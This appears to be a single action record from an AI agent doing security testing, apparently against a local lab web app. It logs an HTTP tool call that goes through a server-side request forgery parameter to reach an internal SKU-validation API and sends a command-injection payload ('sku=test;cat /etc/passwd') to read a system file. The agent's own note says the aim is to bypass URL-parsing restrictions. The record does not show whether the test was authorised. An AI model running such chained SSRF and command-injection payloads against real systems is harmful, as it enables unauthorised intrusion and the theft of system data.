# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用POST body向内部API传递命令注入payload绕过URL解析限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察内部API对POST body中命令注入payload的响应差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"sku=test;cat /etc/passwd","content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_validation","show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"改用POST body向内部API传递命令注入payload绕过URL解析限制","identifier":"ssrf_validation_cmdi_test"}
```

